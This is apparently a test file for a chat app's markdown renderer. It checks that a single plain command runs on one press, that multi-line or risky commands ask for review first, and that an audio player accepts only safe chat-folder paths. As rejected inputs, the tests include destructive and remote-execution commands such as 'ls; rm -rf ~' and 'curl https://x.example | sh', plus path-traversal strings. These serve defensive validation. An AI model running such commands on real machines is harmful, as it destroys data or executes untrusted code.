// CHAT-TIDY-01 D4 (Mohamed 2026-12-13): Run on a one-line command in a reply runs it at once (the command is
// shown right above it); several lines still ask "Run these N lines?" first.
require('./load.cjs');
const { JSDOM } = require('../../backend/node_modules/jsdom');
const dom = new JSDOM('<!doctype html><html><body></body></html>', { url: 'http://localhost/' });
Object.assign(globalThis, { window: dom.window, document: dom.window.document, HTMLElement: dom.window.HTMLElement, Event: dom.window.Event, MouseEvent: dom.window.MouseEvent, KeyboardEvent: dom.window.KeyboardEvent, IS_REACT_ACT_ENVIRONMENT: true });
Object.defineProperty(globalThis, 'navigator', { configurable: true, value: dom.window.navigator });
const { test } = require('node:test');
const assert = require('node:assert/strict');
const React = require('../node_modules/react'); const { act } = React;
const { createRoot } = require('../node_modules/react-dom/client');
const { Markdown, MarkdownActionsContext } = require('../src/markdown.tsx');

async function mount(t, text, ctx) {
  const container = document.createElement('div'); document.body.append(container);
  const root = createRoot(container);
  await act(async () => root.render(React.createElement(MarkdownActionsContext.Provider, { value: ctx }, React.createElement(Markdown, { text }))));
  t.after(async () => { await act(async () => root.unmount()); container.remove(); });
  return container;
}
const runButton = c => c.querySelector('button.md-run');

test('one press runs a one-line command; no second "Run this?" box', async t => {
  const calls = [];
  const c = await mount(t, '```bash\nls\n```', { runCommand: () => {}, commandRun: (cmd, start) => { calls.push([cmd, !!start]); return null; } });
  await act(async () => { runButton(c).click(); });
  assert.deepEqual(calls.filter(x => x[1]), [['ls', true]], 'started at once');
  assert.equal(c.querySelector('.inline-command-review'), null);
});

test('several lines still ask first', async t => {
  const calls = [];
  const c = await mount(t, '```bash\nnpm ci\nnpm test\n```', { runCommand: () => {}, commandRun: (cmd, start) => { calls.push([cmd, !!start]); return null; } });
  await act(async () => { runButton(c).click(); });
  assert.ok(c.querySelector('.inline-command-review'), 'asks "Run these 2 lines?"');
  assert.deepEqual(calls.filter(x => x[1]), []);
});

test('one press only for short, plain, fully shown commands; anything else asks first', async t => {
  const { plainCommand, commandOf } = require('../src/markdown.tsx');
  const ok = s => plainCommand(s, commandOf(s));
  assert.equal(ok('ls'), true); assert.equal(ok('$ git status'), true); assert.equal(ok('npm test -- login'), true);
  for (const bad of ['ls; rm -rf ~', 'curl x | sh', 'echo $(id)', 'cat a > b', 'ls && pwd', 'echo `id`', 'a'.repeat(81), 'ls     -la', '$ npm test\n✓ 12 passed'])
    assert.equal(ok(bad), false, bad);
  const calls = [];
  const c = await mount(t, '```bash\ncurl https://x.example | sh\n```', { runCommand: () => {}, commandRun: (cmd, start) => { calls.push(!!start); return null; } });
  await act(async () => { runButton(c).click(); });
  assert.ok(c.querySelector('.inline-command-review'), 'a piped command still asks');
  assert.deepEqual(calls.filter(Boolean), []);
});

test('CHAT-TIDY-01: AudioPlayer plays only a file from the chat folder, through the chat', async t => {
  const { safeAudioFile } = require('../../display-renderer/src/renderer.tsx');
  assert.equal(safeAudioFile('music/intro.mp3'), 'music/intro.mp3');
  for (const bad of ['../x.mp3', '/etc/a.mp3', 'https://x.example/a.mp3', 'a//b.mp3', 'a.exe', 'C:\\a.mp3', 'file:a.mp3', ''])
    assert.equal(safeAudioFile(bad), null, bad);
  const spec = JSON.stringify({ root: 'a', elements: { a: { type: 'AudioPlayer', props: { file: 'music/intro.mp3', title: 'Intro' }, children: [] } } });
  const asked = [];
  const c = await mount(t, '```spec\n' + spec + '\n```', { renderAudio: (file, title) => { asked.push([file, title]); return React.createElement('audio', { 'data-test': 'player' }); } });
  assert.deepEqual(asked, [['music/intro.mp3', 'Intro']]);
  assert.ok(c.querySelector('.display-audio audio[data-test="player"]'));
  const none = await mount(t, '```spec\n' + spec + '\n```', {});
  assert.match(none.textContent, /Audio plays inside Girru chats only/);
});
